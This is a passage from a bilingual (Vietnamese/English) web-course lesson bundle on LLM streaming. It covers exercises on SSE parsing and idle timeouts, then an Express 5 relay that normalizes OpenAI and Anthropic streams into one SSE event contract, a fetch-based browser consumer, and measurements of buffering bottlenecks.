    <li><strong>Tự tay thử cắt xuống 1 byte/chunk:</strong> Mở <code>chay/llm-3-2-stream-api/03-tu-viet-sse-parser-va-bay-cat-goi.mjs</code>, đổi <code>SLICE_BYTES</code> từ <code>7</code> xuống <code>3</code> rồi xuống <code>1</code> (mỗi chunk đúng 1 byte duy nhất!). Chạy lại và xác nhận <code>parseSseEvents</code> vẫn trả <code>exactMatch=true</code> cho nguyên câu tiếng Việt có dấu.</li>
    <li><strong>Bổ sung ghép tool call cho nhánh OpenAI trong <code>StreamAccumulator</code>:</strong> Ở tệp <code>chay/llm-3-2-stream-api/04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code>, mở rộng <code>consumeOpenAiStream</code> để lặp <code>for (const tc of choice?.delta?.tool_calls ?? [])</code>: lấy <strong><code>tc.index</code></strong> làm khoá cho <code>toolBuffers</code> (không dùng vị trí mảng!), gọi <code>acc.pushToolStart(tc.index, { id: tc.id, name: tc.function.name })</code> ở chunk đầu khi thấy <code>tc.id</code> / <code>tc.function?.name</code>, rồi nối dần <code>acc.pushToolJsonDelta(tc.index, tc.function.arguments)</code> khi <code>tc.function?.arguments</code> có nội dung. Gọi thử vào <code>srvTool</code> (qua <code>new OpenAI({ baseURL: srvTool.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 })</code>) với mảng <code>tools</code> kiểu OpenAI ở bước 1 và kiểm tra nó ghép ra đúng <code>tra_phong({"phong":"B201","ca":"sang"})</code>.</li>
    <li><strong>Thêm bài kiểm tra hết giờ chờ giữa hai chunk:</strong> Thêm Ca <code>F</code> trong <code>04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code> dùng máy chủ HTTP cục bộ đẩy 1 chunk rồi im lặng 2 giây, còn hàm đọc đặt <code>idleTimeoutMs = 200</code> bằng <code>AbortController</code> để ngắt sạch và trả trạng thái <code>IDLE_TIMEOUT</code>. <em>Lưu ý hành vi SDK từ Mục 5:</em> trong <code>openai</code> v5.23.2 (và <code>@anthropic-ai/sdk</code> v1.15.0), sau khi đã nhận header HTTP thì <code>Stream.fromSSEResponse</code> bắt <code>AbortError</code> và thoát vòng <code>for await</code> êm không ném lỗi (còn nếu nổ trước khi có header thì ném <code>APIUserAbortError</code>) — nên hãy lưu <code>abortReason = 'IDLE_TIMEOUT'</code> (hoặc gán <code>acc.abortedReason = 'IDLE_TIMEOUT'</code>) <strong>trước</strong> khi gọi <code>ac.abort()</code>, kiểm tra bằng <code>err instanceof OpenAI.APIUserAbortError</code> (hoặc <code>err instanceof Anthropic.APIUserAbortError</code>) / <code>err?.name === 'AbortError'</code> khi <code>abortReason !== null</code> (không dựa vào <code>err?.name === 'APIUserAbortError'</code> vì <code>openai</code> v5.23.2 giữ <code>err.name</code> là <code>'Error'</code>), và ánh xạ sang trạng thái <code>'IDLE_TIMEOUT'</code> trong <code>finalize()</code>.</li>
  </ol>
  <p><strong>Đạt khi:</strong> <code>03-tu-viet-sse-parser-va-bay-cat-goi.mjs</code> in <code>exactMatch=true</code> ngay cả ở mức <code>SLICE_BYTES = 1</code>, và tệp <code>04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code> sửa xong chạy xanh đủ 6 ca (gồm ghép tool OpenAI và ngắt <code>IDLE_TIMEOUT</code> sau 200 ms) rồi thoát gọn dưới 2 giây.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Server-Sent Events — SSE (Sự kiện đẩy từ server)</span><span class="v">Định dạng stream một chiều trên HTTP (<code>text/event-stream</code>), đẩy từng khung văn bản ngăn cách nhau bằng dòng trống (<code>&#92;n&#92;n</code>).</span></div>
  <div class="kv"><span class="k">Delta (Phần chênh lệch)</span><span class="v">Chỉ mẩu chữ hoặc mẩu JSON mới sinh thêm trong từng chunk, không gửi lặp toàn bộ đoạn trước đó để tiết kiệm băng thông.</span></div>
  <div class="kv"><span class="k">Sentinel / <code>[DONE]</code> (Dấu hiệu kết thúc luồng)</span><span class="v">Chuỗi chữ không phải JSON nằm trong khung cuối <code>data: [DONE]</code> của OpenAI để báo luồng đã xong.</span></div>
  <div class="kv"><span class="k">UTF-8 Stream Decoding (Giải mã UTF-8 theo luồng)</span><span class="v">Gọi <code>TextDecoder.decode(chunk, { stream: true })</code> để giữ các byte lẻ của chữ tiếng Việt 3 byte khi bị gói TCP cắt đôi, tránh biến thành ký tự lỗi <code>U+FFFD</code>.</span></div>
  <div class="kv"><span class="k">Stateful Frame Buffer (Bộ đệm giữ khung có trạng thái)</span><span class="v">Biến chuỗi lưu phần đuôi dang dở giữa các lần <code>reader.read()</code>, chỉ tách và xử lý các khung SSE đã đủ dấu <code>&#92;n&#92;n</code>.</span></div>
  <div class="kv"><span class="k">Stream Accumulator (Bộ ghép luồng)</span><span class="v">Lớp gom chữ, mảnh JSON gọi tool, usage và lý do dừng để kết luận câu trả lời có hoàn chỉnh và an toàn lưu CSDL hay không.</span></div>
  <div class="kv"><span class="k">Idle Chunk Timeout (Hết giờ chờ giữa hai mẩu)</span><span class="v">Đồng hồ canh được đặt lại mỗi khi có chunk mới về; cắt kết nối bị treo im mà không giết oan câu trả lời dài đang chảy đều.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Thêm <code>stream: true</code> đổi phản hồi từ một cục JSON sang luồng <code>text/event-stream</code> (SSE) đẩy từng mảnh chữ (delta) ngay khi model sinh ra.</li>
  <li>OpenAI đẩy các khung <code>data:</code> kết thúc bằng <code>data: [DONE]</code> và cần <code>stream_options: { include_usage: true }</code> (tạo chunk cuối có <code>choices: []</code>) mới trả số token; Anthropic đẩy chuỗi sự kiện có tên (<code>message_start</code> → <code>content_block_delta</code> → <code>message_delta</code> → <code>message_stop</code>) với usage chia làm hai ở <code>message_start</code> và <code>message_delta</code>.</li>
  <li>SDK chính thức (<code>openai</code>, <code>@anthropic-ai/sdk</code>) chuyển luồng SSE thành vòng <code>for await</code> có kiểu rõ ràng (kèm tiện ích như <code>an.messages.stream().finalMessage()</code>) và tự lọc khung <code>ping</code> giữ kết nối.</li>
  <li>Khi tự đọc SSE bằng <code>fetch</code> + <code>ReadableStream</code>, bắt buộc dùng <code>TextDecoder.decode(chunk, { stream: true })</code> kết hợp bộ đệm giữ khung chuẩn hoá <code>&#92;r&#92;n</code> để không làm hỏng dấu tiếng Việt hay gãy JSON giữa hai gói TCP.</li>
  <li>Đừng tin vòng <code>for await</code> thoát êm là đã hoàn tất: luôn theo dõi <code>sawTerminal</code>, gom mảnh JSON tool theo <code>index</code> tới cuối luồng, và phân biệt <code>COMPLETED</code>, <code>TRUNCATED_MAX_TOKENS</code> với <code>INCOMPLETE_STREAM</code> trước khi ghi vào PostgreSQL.</li>
  <li>Bảo vệ server khỏi luồng chạy quá đà hoặc treo im (OWASP LLM10) bằng 3 chốt phía client: trần <code>maxChars</code> + <code>AbortController</code>, trần <code>maxBufferBytes</code> của bộ đệm SSE và đồng hồ <code>idleTimeoutMs</code>. Bài tiếp theo (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a>), bạn sẽ chuyển tiếp luồng này từ backend ra trình duyệt qua SSE mà không bị proxy gom đệm!</li>
</ul>

<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OpenAI API Reference — Chat Completions &amp; Streaming</span><span class="lc-sub">Tài liệu chính thức về <code>stream</code>, <code>stream_options.include_usage</code>, cấu trúc <code>ChatCompletionChunk</code>, <code>finish_reason</code> và dấu hiệu <code>data: [DONE]</code>.</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Anthropic Docs — Messages API &amp; Streaming Events</span><span class="lc-sub">Đặc tả chính thức chuỗi sự kiện SSE của Anthropic: <code>message_start</code>, <code>content_block_delta</code>, <code>ping</code>, <code>message_delta</code> và <code>message_stop</code>.</span></span>
</a>
<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">WHATWG HTML Living Standard — Server-Sent Events</span><span class="lc-sub">Chuẩn gốc quy định cách phân tích khung SSE: trường <code>event</code>, <code>data</code>, dòng chú thích, dấu xuống dòng CRLF/LF và quy tắc bỏ khoảng trắng đầu.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Server-Sent Events</span><span class="lc-sub">Tài liệu dễ tra cứu về cơ chế <code>text/event-stream</code> trên HTTP và cách client web đọc luồng sự kiện.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Chuẩn an toàn ứng dụng LLM, gồm LLM05 (Improper Output Handling) và LLM10 (Unbounded Consumption) khi đọc và ghép luồng output từ model.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.3 — Forwarding the stream to a web client via SSE|||3.3 — Chuyển tiếp stream cho client web qua SSE",
      slug: "llm-3-3-sse-web",
      type: "LESSON",
      isFreePreview: true,
      description: "Xây tầng trung gian Express chuyển tiếp stream từ OpenAI và Anthropic ra trình duyệt qua SSE với hợp đồng sự kiện thống nhất, gỡ 4 cổ chai buffer (code, gzip, nginx, backpressure), đóng kết nối sạch khi lỗi giữa luồng và phòng thủ SSE injection lẫn slow-read.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.3 · Streaming responses</span>
<h2>Forwarding an LLM stream to a web client via SSE without buffering, leaks, or mid-stream crashes</h2>
<p class="lead">In <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Lesson 3.2</a>, your Node.js script successfully read streamed chunks from OpenAI and Anthropic. Real web users do not sit inside your terminal — they sit in a browser behind Cloudflare and nginx. This lesson teaches you how to build an Express SSE relay that keeps your API key private, unifies multiple LLM providers into one clean event contract, removes all four buffering bottlenecks so text genuinely streams word-by-word, closes connections cleanly even when upstream fails mid-sentence, and defends your VPS against SSE injection and slow-read attacks.</p>

<h3>1. The relay architecture: why the browser never calls the LLM directly, and why LLM chat uses POST + fetch instead of EventSource</h3>
<p>Picture a busy restaurant. The LLM provider is the <strong>kitchen</strong> (it has expensive ingredients and hot stoves), your Express backend is the <strong>waiter carrying each dish out the moment it is plated</strong>, and the browser is the <strong>guest at the table</strong>. If you let guests walk straight into the kitchen — calling the LLM API directly from frontend JavaScript — four things go wrong immediately: your API key is exposed in DevTools for anyone to steal and run up your bill, you cannot enforce login or per-user daily token caps, cross-origin (CORS) rules block or complicate requests, and your backend never sees the conversation to persist it in PostgreSQL.</p>
<p>So every production AI feature puts a <strong>relay layer</strong> (backend proxy) in between: the browser talks to your Express endpoint, Express attaches the secret API key from <code>process.env</code>, calls the LLM with <code>stream: true</code>, and forwards each text piece back to the browser over <strong>Server-Sent Events (SSE)</strong> as soon as it arrives.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API &amp; System Design — Lesson 10.4 (Real-time APIs: polling, SSE or WebSocket)</a>: SSE delivers one-way server-to-client updates over a single long-lived HTTP <code>text/event-stream</code> response using <code>event:</code>/<code>data:</code> frames separated by a blank line, comment heartbeats (<code>: ping</code>), and header hints against compression/proxy buffering. You can also review transport fundamentals in <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-9-1-polling-sse">Networking for Developers — Lesson 9.1</a>. Rather than repeating protocol selection or dashboard fan-out, this lesson focuses exclusively on <strong>relaying finite LLM token streams</strong> from Express to a web client.</p></div>

<p>Here is the first surprise that trips up almost every developer moving from notification SSE to AI chat SSE: <strong>do not default to the browser's built-in <code>new EventSource(url)</code> for LLM chat</strong>. Compare the two patterns side by side:</p>

<table>
<thead>
<tr>
<th>Criterion</th>
<th><code>new EventSource(url)</code> (GET)</th>
<th><code>fetch(url, { method: 'POST' })</code> + <code>ReadableStream</code></th>
</tr>
</thead>
<tbody>
<tr>
<td><strong>HTTP method &amp; payload</strong></td>
<td><code>GET</code> only — prompt must be stuffed into the URL query string (hits URL length limits and leaks user prompts into nginx/proxy access logs)</td>
<td><code>POST</code> with a JSON body — safely sends long prompts, conversation history arrays, and model options</td>
</tr>
<tr>
<td><strong>Auth headers</strong></td>
<td>Can only send cookies (via <code>{ withCredentials: true }</code>); cannot attach custom headers like <code>Authorization: Bearer …</code> or CSRF tokens natively</td>
<td>Full control over custom headers (<code>Authorization</code>, CSRF tokens) plus cookie handling via the <code>credentials</code> option</td>
</tr>
<tr>
<td><strong>When a finite LLM reply finishes</strong></td>
<td>Treats stream end as a dropped connection and <strong>auto-reconnects</strong> unless the client explicitly calls <code>es.close()</code> on a custom event — risking accidental double-billing</td>
<td>Reads until <code>done: true</code> and stops cleanly; zero accidental retries of paid LLM calls</td>
</tr>
<tr>
<td><strong>Handling HTTP 400 / 401 / 429 errors</strong></td>
<td>Fires a generic opaque <code>onerror</code> without exposing the JSON error body or <code>Retry-After</code> header</td>
<td>Reads <code>resp.status</code>, <code>resp.headers</code>, and <code>await resp.json()</code> normally before entering the stream loop</td>
</tr>
</tbody>
</table>

<p>The second crucial architectural decision is <strong>normalizing the SSE event contract at your backend</strong>. Remember from <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Lesson 3.2</a> that OpenAI sends <code>choices[0].delta.content</code> ending in <code>[DONE]</code>, while Anthropic sends <code>message_start</code>, <code>content_block_delta</code> (<code>text_delta</code>), and <code>message_stop</code>. Never blindly pipe raw upstream bytes straight to the browser. Instead, translate every provider into <strong>your own small, stable application protocol</strong>:</p>
<ul>
<li><code>event: meta</code> — sent once when the stream opens (<code>requestId</code>, model role/alias).</li>
<li><code>event: delta</code> — sent for each incremental text piece (<code>{"text":"…"}</code>).</li>
<li><code>event: done</code> — sent once on clean completion with normalized <code>finishReason</code> and <code>usage</code>.</li>
<li><code>event: error</code> — sent if something breaks <em>after</em> HTTP <code>200</code> headers were already committed (sanitized code + message, never raw stack traces or provider internals).</li>
</ul>

<div class="note-ct"><p><strong>Real production architecture on cuongthai.com:</strong> All AI calls on cuongthai.com go through a single gateway layer with automatic failover (gateway 1 → gateway 2 → gateway 3) and a "task → model" mapping controlled by environment variables. Because the backend normalizes provider streams into one app-level SSE format, switching a task from one model/provider to another — or failing over to a backup gateway — requires <strong>zero frontend code changes</strong>.</p></div>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Browser sends POST JSON</span><span class="lz-d"><code>fetch('/api/chat/stream', { method: 'POST' })</code> with auth credentials and conversation message; no LLM API key anywhere in frontend code.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Edge &amp; Reverse Proxy</span><span class="lz-d">Cloudflare and nginx route the request to Express with buffering and gzip disabled for SSE routes.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Express validates &amp; opens LLM stream</span><span class="lz-d">Verifies user session, input schema, and quota; calls OpenAI or Anthropic with <code>stream: true</code> using server-side secret key.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Normalize &amp; push immediately</span><span class="lz-d">Translates provider-specific chunks into unified <code>meta</code> / <code>delta</code> / <code>done</code> JSON frames and writes them immediately without accumulating.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Browser reads ReadableStream</span><span class="lz-d">Decodes chunks with <code>TextDecoder({ stream: true })</code>, parses SSE frames, renders text live, and closes cleanly on <code>done</code>.</span></div>
</div>

<h4>Step-by-step live run 1: Express 5 normalizing both OpenAI and Anthropic streams into one web SSE contract</h4>
<p><em>Note on the demos in this lesson:</em> All outputs below were executed locally against the course's mock LLM server (<code>cong-cu/llm-gia.mjs</code>) on macOS arm64, Node v26.8.1 (single run; timings will differ on your machine). Real model wording will vary, but the HTTP protocol, official SDK calls (<code>openai</code> v5.23.2 and <code>@anthropic-ai/sdk</code> v1.15.0), Express 5 SSE headers, and wire frames are identical to production — on your own machine, swap <code>baseURL</code> and set your real API key via environment variables.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs (Express 5 relay normalizing OpenAI &amp; Anthropic)</span>
const ANTHROPIC_FINISH_MAP = {
  end_turn: 'stop',
  max_tokens: 'length',
  tool_use: 'tool_calls',
};

function sendSse(res, eventName, payload) {
  if (res.writableEnded || res.destroyed) return false;
  return res.write(&#96;event: &#36;{eventName}&#92;ndata: &#36;{JSON.stringify(payload)}&#92;n&#92;n&#96;);
}

app.post('/api/chat/stream', async (req, res) =&gt; {
  const { provider = 'openai', message } = req.body ?? {};
  const userId = req.get('x-user-id');

  <span class="tok-comment">// Validate auth and input BEFORE sending HTTP 200 SSE headers</span>
  if (!userId) return res.status(401).json({ code: 'UNAUTHORIZED', message: 'Thiếu xác thực người dùng' });
  if (typeof message !== 'string' || !message.trim()) {
    return res.status(400).json({ code: 'INVALID_INPUT', message: 'Tin nhắn không được rỗng' });
  }
  if (provider !== 'openai' &amp;&amp; provider !== 'anthropic') {
    return res.status(400).json({ code: 'UNSUPPORTED_PROVIDER', message: 'Provider không hợp lệ' });
  }

  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const requestId = &#96;req_&#36;{provider}_&#36;{Date.now().toString(36)}&#96;;
  sendSse(res, 'meta', { requestId, provider, model: provider === 'openai' ? 'MODEL_CHAT_OA' : 'MODEL_CHAT_AN' });

  let finishReason = null;
  let usage = null;
  let deltaCount = 0;

  try {
    if (provider === 'openai') {
      const stream = await openai.chat.completions.create({
        model: 'MODEL_CHAT_OA',
        stream: true,
        stream_options: { include_usage: true },
        messages: [
          { role: 'system', content: 'Bạn là trợ lý đặt phòng LabFlow.' },
          { role: 'user', content: message },
        ],
      });
      for await (const chunk of stream) {
        const text = chunk.choices?.[0]?.delta?.content;
        if (text) {
          deltaCount++;
          sendSse(res, 'delta', { text });
        }
        if (chunk.choices?.[0]?.finish_reason) finishReason = chunk.choices[0].finish_reason;
        if (chunk.usage) {
          usage = { inputTokens: chunk.usage.prompt_tokens, outputTokens: chunk.usage.completion_tokens };
        }
      }
    } else {
      const stream = await anthropic.messages.create({
        model: 'MODEL_CHAT_AN',
        max_tokens: 256,
        stream: true,
        system: 'Bạn là trợ lý đặt phòng LabFlow.',
        messages: [{ role: 'user', content: message }],
      });
      let inputTokens = 0;
      let outputTokens = 0;
      for await (const ev of stream) {
        if (ev.type === 'message_start') inputTokens = ev.message?.usage?.input_tokens ?? 0;
        if (ev.type === 'content_block_delta' &amp;&amp; ev.delta?.type === 'text_delta') {
          deltaCount++;
          sendSse(res, 'delta', { text: ev.delta.text });
        }
        if (ev.type === 'message_delta') {
          const sr = ev.delta?.stop_reason;
          finishReason = sr ? (ANTHROPIC_FINISH_MAP[sr] ?? sr) : finishReason;
          outputTokens = ev.usage?.output_tokens ?? outputTokens;
        }
      }
      usage = { inputTokens, outputTokens };
    }

    sendSse(res, 'done', { requestId, finishReason, deltaCount, usage });
  } catch (err) {
    sendSse(res, 'error', { code: 'UPSTREAM_ERROR', message: 'Không thể hoàn tất phản hồi AI' });
  } finally {
    if (!res.writableEnded) res.end();
  }
});</code></pre>

<p>On the browser side, the client uses one unified <code>consumeWebSse()</code> helper: notice how it checks <code>if (!resp.ok)</code> to parse <code>400</code>/<code>401</code>/<code>429</code> JSON errors and <code>Retry-After</code> <em>before</em> touching <code>resp.body.getReader()</code>, then decodes streaming UTF-8 bytes and splits SSE frames on blank lines (<code>&#92;n&#92;n</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs (web client consumer)</span>
async function consumeWebSse(provider) {
  const t0 = performance.now();
  const resp = await fetch(&#96;http://127.0.0.1:&#36;{APP_PORT}/api/chat/stream&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-user-id': 'SE180101' },
    body: JSON.stringify({ provider, message: 'Phòng B201 sáng mai trống không?' }),
  });

  <span class="tok-comment">// Read 400/401/429 JSON error bodies &amp; Retry-After BEFORE opening ReadableStream</span>
  if (!resp.ok) {
    const errBody = await resp.json().catch(() =&gt; ({}));
    const retryAfter = resp.headers.get('retry-after');
    throw new Error(&#96;HTTP &#36;{resp.status} &#36;{errBody.code ?? 'ERROR'}&#36;{retryAfter ? &#96; (Retry-After: &#36;{retryAfter}s)&#96; : ''}: &#36;{errBody.message ?? ''}&#96;);
  }

  const reader = resp.body.getReader();
  const decoder = new TextDecoder('utf-8');
  let buf = '', firstDeltaMs = null, fullText = '', leakedKey = false, donePayload = null;
  const eventCounts = {};

  while (true) {
    const { value, done } = await reader.read();
    if (done) break;
    const decoded = decoder.decode(value, { stream: true });
    if (decoded.includes(SECRET_API_KEY)) leakedKey = true;
    buf += decoded.replace(/&#92;r&#92;n/g, '&#92;n');

    let sep;
    while ((sep = buf.indexOf('&#92;n&#92;n')) !== -1) {
      const frame = buf.slice(0, sep);
      buf = buf.slice(sep + 2);
      let eventName = 'message';
      const dataLines = [];
      for (const line of frame.split('&#92;n')) {
        if (!line || line.startsWith(':')) continue;
        if (line.startsWith('event:')) eventName = line.slice(6).trim();
        else if (line.startsWith('data:')) dataLines.push(line.slice(5).trimStart());
      }
      if (!dataLines.length) continue;
      const payload = JSON.parse(dataLines.join('&#92;n'));
      eventCounts[eventName] = (eventCounts[eventName] ?? 0) + 1;
      if (eventName === 'delta') {
        if (firstDeltaMs === null) firstDeltaMs = Math.round(performance.now() - t0);
        fullText += payload.text;
      } else if (eventName === 'done') {
        donePayload = payload;
      }
    }
  }
  return { firstDeltaMs, totalMs: Math.round(performance.now() - t0), eventCounts, donePayload, fullText, leakedKey };
}</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs</code></pre>
<div class="out">=== PROVIDER: OPENAI ===
HTTP 200 | content-type=text/event-stream; charset=utf-8
cache-control=no-cache, no-transform | x-accel-buffering=no
Events={"meta":1,"delta":16,"done":1} | FirstDelta=67ms | Total=498ms
Done: finishReason=stop | usage={"inputTokens":25,"outputTokens":19} | apiKeyLeaked=false
Text: Phòng B201 còn trống từ 09:00 đến 11:00 sáng mai. Bạn có muốn giữ chỗ không?
=== PROVIDER: ANTHROPIC ===
HTTP 200 | content-type=text/event-stream; charset=utf-8
cache-control=no-cache, no-transform | x-accel-buffering=no
Events={"meta":1,"delta":16,"done":1} | FirstDelta=48ms | Total=477ms
Done: finishReason=stop | usage={"inputTokens":16,"outputTokens":19} | apiKeyLeaked=false
Text: Phòng B201 còn trống từ 09:00 đến 11:00 sáng mai. Bạn có muốn giữ chỗ không?</div>

<p>Read those two blocks side by side: even though OpenAI and Anthropic speak completely different wire formats upstream, the browser client ran the <em>exact same</em> <code>consumeWebSse()</code> loop and received identical <code>Events={"meta":1,"delta":16,"done":1}</code>, normalized <code>finishReason=stop</code> (with <code>ANTHROPIC_FINISH_MAP</code> also mapping <code>max_tokens → length</code> and <code>tool_use → tool_calls</code>), first text in <code>48–67 ms</code> instead of waiting <code>~480 ms</code>, and <code>apiKeyLeaked=false</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Piping raw OpenAI/Anthropic SSE bytes straight to the browser or using <code>EventSource</code> on a paid chat endpoint.</strong> If you forward raw provider SSE directly to React, your frontend becomes hardcoded to one vendor's schema (<code>choices[0].delta</code> vs <code>content_block_delta</code>) and any upstream error payload risks leaking internal gateway URLs or model IDs. Worse, if you expose a finite LLM stream on <code>GET</code> and open it with <code>new EventSource()</code> without closing on a terminal event, the browser automatically reconnects after a few seconds and triggers the exact same paid LLM prompt in an infinite loop.</p></div>

<h3>2. Do not buffer the full response before sending: the four bottlenecks that turn live streaming into a frozen screen</h3>
<p>Imagine a conveyor belt delivering freshly baked pastries from the kitchen to the front counter. If even <em>one</em> station along the belt decides to wait until a whole crate of 20 pastries fills up before passing anything forward, customers stare at an empty counter for 8 seconds and then get hit with 20 pastries in a single millisecond. In web streaming, that station is called a <strong>buffer</strong> (holding bytes in memory before flushing them downstream).</p>
<p>This is the single most common bug students and junior engineers hit when deploying an AI feature: <em>"It streamed word-by-word on <code>localhost:3000</code>, why did it freeze for 8 seconds and dump the whole paragraph at once after I deployed to my VPS?"</em> On a real stack like <strong>cuongthai.com</strong> (<code>Cloudflare → nginx → Docker Compose (Express + Next.js)</code> on a 6 GB RAM VPS), there are <strong>four separate places</strong> where buffering silently kills streaming:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Express code</span><span class="lz-v">Accumulating all chunks inside <code>for await</code> before writing to <code>res</code>, or forgetting <code>res.flushHeaders()</code>. Fix: write every delta immediately and flush headers right away.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · Gzip / Brotli middleware</span><span class="lz-v">Global <code>compression()</code> holds small 20–40 byte SSE deltas in an internal compression window (several KB) waiting for a better compression ratio. Fix: skip compression for <code>text/event-stream</code> and send <code>Cache-Control: no-cache, no-transform</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · Reverse proxy (nginx)</span><span class="lz-v">nginx enables <code>proxy_buffering on</code> by default and holds responses in memory buffers before sending to clients. Fix: send <code>X-Accel-Buffering: no</code> from Express AND configure <code>proxy_buffering off; gzip off;</code> on the streaming <code>location</code> block.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · CDN / Edge &amp; TCP Backpressure</span><span class="lz-v">CDNs can re-compress or buffer unless <code>no-transform</code> / chunked streaming is respected (and Cloudflare cuts stalled responses around ~100–125 s with HTTP 524). Conversely, if a slow 3G client stops reading while Express keeps calling <code>res.write()</code> blindly, Node buffers megabytes in VPS RAM unless you honor <code>res.write() === false</code> (backpressure).</span></div>
</div>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/nginx/learn?lessonSlug=nginx-3-3-dem-va-luong-chay">Nginx — Lesson 3.3 (Buffering, and what actually breaks streaming)</a>: how nginx's <code>proxy_buffering</code>, <code>proxy_buffer_size</code>, and upstream responses interact internally. For Node.js stream backpressure mechanics on large files, see <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js — Lesson 3.3</a>. Below we measure all four layers together specifically on an LLM token stream.</p></div>

<h4>Step-by-step live run 2: Measuring all four buffering traps side by side</h4>
<p>Script <code>02-do-buffer-va-gzip-va-proxy.mjs</code> runs the same 19-word mock LLM stream (40 ms initial delay + 35 ms per word) through five real paths: (A) Express buffering in RAM before writing, (B) Express piping SSE through <code>zlib.createGzip()</code> without flushing, (C) a reverse proxy simulating nginx's default <code>proxy_buffering on</code> (16 KB buffer threshold) when Express forgets <code>X-Accel-Buffering: no</code>, (D) the same reverse proxy honoring <code>X-Accel-Buffering: no</code>, and (E) clean unbuffered Express directly.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/02-do-buffer-va-gzip-va-proxy.mjs (good route vs proxy check)</span>
app.post('/good/stream', async (req, res) =&gt; {
  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  if (req.query.accel !== 'omit') res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const stream = await openLlmStream();
  for await (const c of stream) {
    const text = c.choices?.[0]?.delta?.content;
    if (text) res.write(&#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text })}&#92;n&#92;n&#96;);
  }
  res.write(&#96;event: done&#92;ndata: &#36;{JSON.stringify({ finishReason: 'stop' })}&#92;n&#92;n&#96;);
  res.end();
});</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/02-do-buffer-va-gzip-va-proxy.mjs</code></pre>
<div class="out">Kich ban (19 tu tu LLM gia, treDau=40ms, treMoiTu=35ms):
A. Express gom het roi moi gui       | first= 752ms | last= 752ms | spread=   0ms ( 0%) | deltas=19 | BUFFERED_DUMP
B. Express gzip khong flush          | first= 747ms | last= 747ms | spread=   0ms ( 0%) | deltas=19 | BUFFERED_DUMP
C. Proxy buffer ON (thieu header)    | first= 757ms | last= 757ms | spread=   0ms ( 0%) | deltas=19 | BUFFERED_DUMP
D. Proxy + X-Accel-Buffering: no     | first=  46ms | last= 700ms | spread= 654ms (89%) | deltas=19 | REAL_STREAMING
E. Express chuan (truc tiep)         | first=  44ms | last= 689ms | spread= 645ms (89%) | deltas=19 | REAL_STREAMING</div>

<p>Look closely at those numbers (single local run on macOS arm64, Node v26.8.1). In Cases A, B, and C, the client still received all 19 <code>event: delta</code> frames — so a naive unit test checking only <code>deltas === 19</code> would falsely pass! Yet <strong>the first delta arrived at 747–757 ms and spread was 0 ms (0%)</strong>: all 19 deltas hit the browser in the exact same millisecond, completely destroying UX (exactly like the "fake stream" gateway behavior observed on cuongthai.com, noted in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Lesson 3.1</a>). The moment you disable gzip on SSE and include <code>X-Accel-Buffering: no</code> (Case D), the first word arrives in <strong>46 ms</strong> (nearly identical to direct Express at <strong>44 ms</strong>) with an <strong>89% spread</strong> across the full response.</p>

